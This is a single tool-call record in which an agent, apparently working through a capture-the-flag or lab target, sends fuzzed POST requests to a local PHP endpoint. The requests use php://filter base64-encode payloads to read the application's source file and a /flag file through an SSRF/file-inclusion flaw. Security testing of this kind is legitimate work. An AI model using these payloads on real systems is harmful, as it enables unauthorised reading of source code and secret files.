# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"max-requests":2,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fsku_url.php","php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fflag"]}},"identifier":"ssrf_php_filter"}
```

